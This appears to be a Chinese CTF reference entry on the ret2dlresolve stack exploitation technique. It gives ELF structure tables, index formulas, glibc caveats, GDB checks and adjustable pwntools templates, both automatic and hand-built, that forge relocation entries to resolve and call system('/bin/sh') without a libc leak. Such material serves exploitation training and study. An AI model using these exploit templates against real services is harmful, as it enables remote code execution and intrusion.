---
id: stack-ret2dlresolve-32-64
title: "ret2dlresolve 32/64 位：无 libc Leak 伪造 ELF 解析结构"
category: 02-Pwn
subcategory: stack
summary: "利用伪造 Elf_Sym/Elf_Rel(a) 或 link_map 让动态解析器解析 system。"
glibc_versions: ["any (lazy binding; _dl_fixup internals vary by glibc)"]
arch: [amd64, i386]
platform: [linux]
primitives: [stack-overflow, arbitrary-write-to-stage, controlled-reloc-index]
provides: [symbol-resolution, code-execution]
mitigations_bypass: [nx, aslr, pie, partial-relro]
reliability: medium
verified_on: []
tags: [ret2dlresolve, elf64-sym, elf64-rela, elf32-sym, reloc-index, jmprel, dynsym, dynstr, link-map, dl-fixup, no-leak]
sources:
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/binary-exploitation/rop-return-oriented-programing/ret2dlresolve.md"
  - "D:/MyMarkdown/CTF-Resources/ctf-wiki/docs/zh/docs/pwn/linux/user-mode/stackoverflow/x86/advanced-rop/ret2dlresolve.md"
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/binary-exploitation/common-binary-protections-and-bypasses/aslr/ret2plt.md"
---

## 精确特征 / 触发判据（版本差异矩阵、结构体偏移表、常量魔数、识别特征或前提条件）

ret2dlresolve 在**没有 libc 地址泄露**时伪造动态链接器所需的重定位结构，使 `_dl_runtime_resolve`/`_dl_fixup` 按攻击者指定的字符串解析函数（常见为 `system`），并在解析完成后以调用者设置的参数调用它。前提是目标 ELF 为动态链接、存在延迟绑定路径，且攻击者能把伪造结构写到已知可写地址（`.bss`、堆等）。

| 条件 | x86-64 | i386 |
|---|---|---|
| 绑定模式 | No/Partial RELRO 且 lazy binding 可用 | 同左 |
| PLT0 传递 | resolver 由 GOT[2] 跳转，PLT 桩压入**重定位表下标** | resolver 参数是 `.rel.plt` 的**字节偏移** |
| 重定位结构 | `Elf64_Rela`，24 字节 | `Elf32_Rel`，8 字节 |
| 符号结构 | `Elf64_Sym`，24 字节 | `Elf32_Sym`，16 字节 |
| 解析目标 | `DT_JMPREL + reloc_index*24` | `DT_JMPREL + reloc_offset` |
| 符号下标 | `r_info >> 32` | `r_info >> 8` |
| 重定位类型 | `R_X86_64_JUMP_SLOT = 7` | `R_386_JMP_SLOT = 7` |
| 伪造结构对齐 | 符号与重定位均需 24 字节对齐 | 符号 16 字节、重定位 8 字节对齐 |

**Full RELRO / `-z now`**：导入符号在启动时全部解析后，常见 GOT 解析器槽（GOT[1]/GOT[2]）和 PLT0 延迟解析路径不再像 lazy 二进制那样可用，ret2dlresolve 通常失败。GOT 仍可读，ret2plt 泄露仍可能成功；不要混用两套前提。检查：

```bash
readelf -d ./vuln | grep -E 'BIND_NOW|FLAGS|JMPREL|SYMTAB|STRTAB'
readelf -S ./vuln | grep -E '\.(plt|got|rela\.plt|dynsym|dynstr)'
readelf -r ./vuln | head -20
python3 -c "from pwn import *; e=ELF('./vuln',checksec=False); print(e.plt, e.got, e.dynamic_value_by_tag('DT_JMPREL'), e.dynamic_value_by_tag('DT_SYMENT'))"
```

`Elf64_Sym` 布局（小端，字段偏移固定，但 `sizeof` 必须按 ABI 核对）：

| 偏移 | 字段 | 大小 | 伪造值（普通符号查找） |
|---:|---|---:|---|
| 0x00 | `st_name` | 4 | 伪字符串地址 - `DT_STRTAB`/`.dynstr` 基址 |
| 0x04 | `st_info` | 1 | 典型 `0x12`（GLOBAL 绑定、FUNC 类型） |
| 0x05 | `st_other` | 1 | 0（走正常符号查找；非 0 会进入 link_map 快捷分支） |
| 0x06 | `st_shndx` | 2 | 0（`SHN_UNDEF`） |
| 0x08 | `st_value` | 8 | 0（普通查找）；link_map 分支用已知函数指针 |
| 0x10 | `st_size` | 8 | 0 |
| 0x18 | 下一项 | — | 结构体总大小 24 字节 |

`Elf64_Rela` 布局：`r_offset` +0x00（8，解析结果写回地址，需可写）、`r_info` +0x08（8，`(sym_index<<32)|7`）、`r_addend` +0x10（8，通常 0）。ELF 宏：`ELF64_R_SYM(i)=i>>32`、`ELF64_R_TYPE(i)=i & 0xffffffff`、`ELF64_R_INFO(sym,type)=(sym<<32)|type`。i386 的 `Elf32_Sym` 为 `st_name(4), st_value(4), st_size(4), st_info(1), st_other(1), st_shndx(2)`；`Elf32_Rel` 为 `r_offset(4), r_info(4)`，`ELF32_R_INFO(sym,type)=(sym<<8)|type`。

关键公式（所有差值用未截断整数计算，最后按目标字长打包）：

```text
64-bit fake_rela_addr = align24(stage_after_symbols)
reloc_index = (fake_rela_addr - DT_JMPREL) / 24       # 必须是整数
sym_index   = (fake_sym_addr - DT_SYMTAB) / 24        # 必须是整数
r_info      = (sym_index << 32) | 7
st_name     = fake_name_addr - DT_STRTAB

32-bit fake_rel_addr  = stage_after_symbols
reloc_arg   = fake_rel_addr - DT_JMPREL               # 32 位 PLT 桩压入的是字节偏移
sym_index   = (fake_sym_addr - DT_SYMTAB) / 16
r_info      = (sym_index << 8) | 7
st_name     = fake_name_addr - DT_STRTAB
```

## 核心原理与关键约束（只写决定成败的硬约束与绕过条件）

1. **解析器按索引读表**：x86-64 的 `.plt` 桩通常执行 `jmp [got]`，未解析时执行 `push reloc_index; jmp plt0`；`plt0` 再压入 link_map 并跳到 `_dl_runtime_resolve`。因此把重定位项放在 `DT_JMPREL` 后第 `reloc_index` 项（每项 24 字节）即可让解析器看到伪结构。不要把 `reloc_index` 当字节偏移，也不要在 x64 上套用 i386 的 `sym<<8`。
2. **结构必须落在正确索引与正确对齐上**：`dynsym` 与 `rela.plt` 都是定长数组；伪结构地址与表基址的差必须能被表项大小整除。构造时在名称字符串和符号之间、符号与重定位之间加填充，计算 `pad = (-(cursor - table_base)) % entsize`，而不是无条件加一整项。若符号下标很大，解析器的版本/字符串访问可能越界，glibc 的 `DT_VERSYM` 处理会读取对应下标；这是跨 glibc 版本最常见的崩溃点。优先使用 pwntools `Ret2dlresolvePayload`（它会按目标 ELF 组装并处理版本相关细节），或确认目标 glibc 的 `_dl_fixup` 行为后再手写。
3. **字符串与符号的语义**：`st_name` 是相对 `DT_STRTAB` 的偏移，不是绝对地址；写入的必须是以 NUL 结尾的 `"system\0"`。`st_other=0` 时 `_dl_fixup` 走 `_dl_lookup_symbol_x`，可解析未导入的 `system`（只要 libc 在全局搜索域）。`st_value=0`、`st_size=0`、`st_shndx=0` 足以让普通查找工作。`r_offset` 是解析后写回函数地址的地址，必须可写且不要覆盖当前栈控制数据；即使不读取它，也要确保写回不崩。
4. **stage 写入**：用一段 ROP 调 `read(0, STAGE, size)`（或 `gets`/`fread`）把伪结构写入可写内存，然后回到漏洞函数或直接转入 PLT0 调用。stage 的地址必须已知：非 PIE 用 `.bss`；PIE 则先泄露 PIE base；不要把结构放在会被 `read` 截断的输入后不再发送。若输入函数遇 NUL 截断，改用 `read`/长度前缀接口。
5. **触发方式**：x86-64 可返回到 PLT0，并在栈上放 `reloc_index`；resolver 会读取它并最终通过调用约定调用解析出的函数。参数寄存器应在返回到 PLT0 前设好（如 `pop rdi; ret` 指向 `"/bin/sh"`）。若直接进入 PLT0+6 跳过压入 link_map，需要自行在栈上提供 link_map，只有伪造 link_map 路线才这样做。i386 则按 cdecl 在栈上提供 `.rel.plt` 字节偏移、返回地址和 `system` 的参数。
6. **link_map 路线**：当函数没有输出原语、无法做普通泄露时，仍可伪造 `link_map` 利用 `_dl_fixup` 的“已知符号”分支：使 `sym->st_other != 0`，它计算 `value = l->l_addr + sym->st_value`。把 `l_addr` 设为 `system - read` 的差值，把 `st_value` 指向某个已解析函数（如 `read`）的 GOT **值**，就可在不泄露 libc 地址的情况下得到 `system`。这要求：目标 libc 文件/版本与差值匹配、至少一个已知函数的 GOT 槽已解析、可写内存足够放 0x100 字节左右的伪 link_map、调用 `_dl_runtime_resolve(fake_link_map, reloc_index)`。常见做法是用 `PLT0+6` 进入 resolver，栈上依次放 fake link_map 地址与 reloc 参数。`link_map.l_info[tag]` 的偏移 = `offsetof(struct link_map, l_info) + tag*8`；在常见 x86-64 glibc 构建中 `l_info` 起始于 0x40，因此 `DT_STRTAB(5)` 指针在 0x68、`DT_SYMTAB(6)` 在 0x70、`DT_JMPREL(23)` 在 0xf8，但必须用目标 `libc.so.6`/`ld.so` 的符号、`pahole` 或 GDB 验证，不能把该布局当作跨架构常量。
7. **结构版本差异**：`_dl_fixup`、`_dl_runtime_resolve` 的入口保存/恢复协议、符号版本处理和 `l_versions` 访问在不同 glibc 版本会变化。Pwntools 生成的 payload 已针对其支持范围封装，但遇到新 glibc 或 Full RELRO 时仍要核对实际解析路径；禁止只凭“某题 exp 可跑”把偏移和索引移植到其他版本。

## 可直接改参的 Payload / 代码片段 / 命令（完整可改参的 C/Python/pwntools/Frida/GDB/HTTP 片段）

**pwntools 推荐流程（x86-64/i386 均可）**：

```python
from pwn import *
context.binary = elf = ELF("./vuln", checksec=False)
io = process("./vuln")              # 远程改 remote(HOST, PORT)

rop = ROP(elf)
dl = Ret2dlresolvePayload(elf, symbol="system", args=["/bin/sh"])
print("stage =", hex(dl.data_addr), "payload len =", len(dl.payload))
rop.read(0, dl.data_addr)           # 先用目标实际函数读入伪结构
rop.ret2dlresolve(dl)               # 自动生成 PLT0/索引/调用链
chain = rop.chain()
# 溢出输入若是 read，可直接发 NUL；若是 gets/sendline，需用程序实际接受的字节
io.sendline(chain)
io.sendline(dl.payload)
io.interactive()
```

**x86-64 手工构造核心（可用于核对 pwntools 或改造）**：

```python
from pwn import *
def fake_x64(elf, base, name="system", cmd=b"/bin/sh\x00"):
    plt0   = elf.get_section_by_name(".plt").header.sh_addr
    jmprel = elf.get_section_by_name(".rela.plt").header.sh_addr
    dynsym = elf.get_section_by_name(".dynsym").header.sh_addr
    strtab = elf.get_section_by_name(".dynstr").header.sh_addr
    blob, name_addr = b"", base
    blob += name.encode() + b"\x00"
    blob += b"\x00" * (-(base + len(blob) - dynsym) % 24)
    sym_addr = base + len(blob)
    sym_idx = (sym_addr - dynsym) // 24
    blob += flat(p32(name_addr - strtab), p8(0x12), p8(0), p16(0), p64(0), p64(0))
    blob += b"\x00" * (-(base + len(blob) - jmprel) % 24)
    rel_addr = base + len(blob)
    rel_idx = (rel_addr - jmprel) // 24
    blob += flat(p64(base + 0x800), p64((sym_idx << 32) | 7), p64(0))
    cmd_addr = base + len(blob)
    blob += cmd
    return blob, rel_idx, cmd_addr
# blob, reloc_index, cmd = fake_x64(elf, elf.bss() + 0x200)
# 用 read 把 blob 写入 elf.bss()+0x200；触发链: pop rdi; cmd; plt0; reloc_index; 0
# 末尾 0 是 system 返回后的占位返回地址，也可换成 exit@plt（若需要优雅退出）
```

**i386 结构打包与调用顺序**：

```python
# 从 dt_jmprel / dt_symtab / dt_strtab 计算；下方为字节布局示意
sym = p32(name_idx) + p32(0) + p32(0) + p8(0x12) + p8(0) + p16(0)  # 16 bytes
rel = p32(got_scratch) + p32((sym_index << 8) | 7)                  # 8 bytes
# plt0 后栈布局(从低地址到高地址): reloc_arg, return_addr, arg1("..."的地址)
chain = flat(plt0, rel_addr - jmprel, 0xdeadbeef, binsh)
```

GDB 核对解析入口与索引：

```gdb
b *_dl_runtime_resolve
b *fake_rela_address
# 触发后查看栈：x/6gx $rsp；确认 reloc_index 与 (JMPREL + index*24) 对齐
p/x ((Elf64_Rela*)DT_JMPREL + RELOC_INDEX)->r_info
p/x ELF64_R_SYM(((Elf64_Rela*)DT_JMPREL + RELOC_INDEX)->r_info)
```

## 失败模式与排障（列出最常见的 3~5 种翻车原因与直接修法）

| 症状 | 根因 | 直接修法 |
|---|---|---|
| resolver 直接 SIGSEGV 或读到随机字符串 | x64 把 `reloc_index` 传成字节偏移、结构未按 24 字节对齐、`st_name` 用了绝对地址 | 用 `(fake_rela-JMPREL)/24` 与 `(fake_sym-SYMTAB)/24` 计算；对齐填充到整数项；`st_name = fake_name-DT_STRTAB` |
| 在 `_dl_fixup` 的 `vernum`/`l_versions` 附近崩溃 | 伪符号下标越过真实 `.dynsym`，glibc 符号版本读取越界；不同版本代码路径不同 | 优先用 `Ret2dlresolvePayload`；确认目标 glibc 的 `DT_VERSYM` 处理；把符号放在更靠近 `.dynsym` 的下标或改用伪造 link_map 分支 |
| 解析出地址但调用时参数不对 | x64 未把 `"/bin/sh"` 放入 rdi；i386 `system` 参数位置/返回地址布局错误；`plt0+6` 少传 link_map | x64 先 `pop rdi; cmd` 再进 PLT0；i386 按 cdecl 放 reloc_arg、返回地址、参数；只有伪造 link_map 才用 `PLT0+6` 并补 fake link_map |
| 工作区写入后提示只读或崩溃 | 落在 Full RELRO 的 GOT、只读段，或 `r_offset` 指向不可写地址 | 用 `checksec` 和 `readelf -d` 确认 lazy binding；stage 放 `.bss`/堆；`r_offset` 改为独立可写 scratch 地址 |
| 本地成功、换 libc 后失败 | 伪造结构依赖具体 glibc 的 `_dl_fixup`、版本表和 resolver 栈协议；link_map 分支还依赖 `system-read` 差值 | 固定目标题目提供的 libc/ld；使用其符号或调试版核对；重新生成 payload，不硬编码索引与差值 |
